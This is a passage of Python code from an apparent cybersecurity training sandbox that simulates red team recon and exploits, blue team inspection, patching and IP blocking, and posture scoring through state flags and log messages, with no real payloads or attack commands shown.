                        f"Blue Team SOC flagged suspicious activity on {d['domain']}: {d['vuln']['title']}.",
                        technique=d["vuln"]["mitre"],
                    )
            return self._snapshot_locked()

    def red_recon(self, domain_id: str) -> tuple[dict, str]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            st = self.domains_state[domain_id]
            st["recon_done"] = True
            msg = (
                f"Recon on {d['domain']}: Port {d['port']}/tcp ({d['service']}) open. "
                f"Identified potential {d['vuln']['title']} at {d['vuln']['endpoint']}."
            )
            self._log("RED", domain_id, "Reconnaissance Scan", "INFO", msg, technique="NPath / WaveTrace Recon")
            return self._snapshot_locked(), msg

    def red_exploit(self, domain_id: str, payload: str = "") -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            st = self.domains_state[domain_id]
            if st["patched"]:
                msg = f"Exploit blocked on {d['domain']}: Blue Team already applied '{d['blue_action']['label']}'."
                self._log("BLUE", domain_id, "Exploit Blocked", "LOW", msg, technique=d["vuln"]["cwe"])
                return self._snapshot_locked(), {"success": False, "message": msg, "flag": None}

            st["recon_done"] = True
            st["compromised"] = True
            st["under_attack"] = True
            st["alerts"] += 1
            st["captured_flag"] = d["vuln"]["flag"]
            used_payload = (payload or "").strip() or d["vuln"]["sample_payload"]
            msg = f"Exploited {d['domain']} via {d['vuln']['title']} (payload: {used_payload[:80]}) -> Captured {d['vuln']['flag']}"
            self._log("RED", domain_id, f"Exploit: {d['vuln']['title']}", d["vuln"]["severity"], msg, technique=d["vuln"]["mitre"])
            return self._snapshot_locked(), {"success": True, "message": msg, "flag": d["vuln"]["flag"]}

    def blue_inspect(self, domain_id: str) -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            st = self.domains_state[domain_id]
            st["inspected"] = True
            msg = f"Inspected {d['domain']} telemetry: {d['blue_action']['siem_indicator']} | {d['blue_action']['network_indicator']}"
            self._log("BLUE", domain_id, "SIEM & Packet Inspection", "INFO", msg, technique=d["vuln"]["cwe"])
            return self._snapshot_locked(), {
                "siem": d["blue_action"]["siem_indicator"],
                "network": d["blue_action"]["network_indicator"],
                "why_reason": d["vuln"]["why_reason"],
            }

    def blue_patch(self, domain_id: str) -> tuple[dict, str]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            st = self.domains_state[domain_id]
            st["patched"] = True
            st["compromised"] = False
            st["under_attack"] = False
            st["inspected"] = True
            msg = f"Patched {d['domain']}: {d['blue_action']['patch_summary']}"
            self._log("BLUE", domain_id, d["blue_action"]["label"], "LOW", msg, technique=d["vuln"]["cwe"])
            return self._snapshot_locked(), msg

    def blue_block_ip(self, ip: str) -> tuple[dict, str]:
        ip = (ip or "").strip()
        if not ip or len(ip) > 45:
            raise ValueError("Valid attacker IP required.")
        with self._lock:
            if ip not in self.blocked_ips:
                self.blocked_ips.append(ip)
                # Clear active under_attack status on domains targeted by that IP
                for d_id, st in self.domains_state.items():
                    if st.get("last_attacker_ip") == ip:
                        st["under_attack"] = False
            msg = f"Blocked attacker IP {ip} at Zoloto edge WAF."
            self._log("BLUE", "status", "WAF IP Block", "LOW", msg, source_ip=ip)
            return self._snapshot_locked(), msg

    def normal_interact(self, domain_id: str, query: str = "") -> tuple[dict, dict]:
        if domain_id not in DOMAIN_MAP:
            raise ValueError("Unknown Zoloto domain.")
        d = DOMAIN_MAP[domain_id]
        with self._lock:
            q_clean = (query or "").strip()[:100]
            action_text = f"Searched '{q_clean}'" if q_clean else f"Accessed {d['name']}"
            self._log("USER", domain_id, action_text, "INFO", f"Normal user {action_text.lower()} on {d['domain']}.")
            results = d["normal_data"].get("sample_results", [])
            if q_clean and results:
                filtered = [
                    r for r in results
                    if q_clean.lower() in r["title"].lower() or q_clean.lower() in r["snippet"].lower()
                ]
                results = filtered or results
            return self._snapshot_locked(), {"query": q_clean, "results": results}

    def _snapshot_locked(self) -> dict:
        compromised_count = sum(1 for s in self.domains_state.values() if s["compromised"])
        patched_count = sum(1 for s in self.domains_state.values() if s["patched"])
        under_attack_count = sum(1 for s in self.domains_state.values() if s["under_attack"])

        # Security posture score (100 = all patched/clean, drops for compromised & unpatched)
        penalty = compromised_count * 12 + under_attack_count * 4
        bonus = patched_count * 2
        posture = max(0, min(100, 70 - penalty + bonus)) if compromised_count or patched_count or under_attack_count else 70
        if patched_count == len(DOMAINS) and compromised_count == 0:
            posture = 100

        if posture >= 90:
            grade = "A"
        elif posture >= 75:
            grade = "B"
        elif posture >= 55:
            grade = "C"
        elif posture >= 35:
            grade = "D"
        else:
            grade = "F"

        domains_out = []
        for d in DOMAINS:
            st = self.domains_state[d["id"]]
            domains_out.append({
                **d,
                "state": dict(st),
            })

        return {
            "role": self.role,
            "guided": self.guided,
            "auto_running": self.auto_running,
            "tick_count": self.tick_count,
            "blocked_ips": list(self.blocked_ips),
            "stats": {
                "total_domains": len(DOMAINS),
                "compromised": compromised_count,
                "patched": patched_count,
                "under_attack": under_attack_count,
                "posture_score": posture,
                "grade": grade,
            },
            "domains": domains_out,
            "events": list(self.events),
        }

    def snapshot(self) -> dict:
        with self._lock:
            return self._snapshot_locked()


ZOLOTO_SANDBOX = ZolotoSandbox()
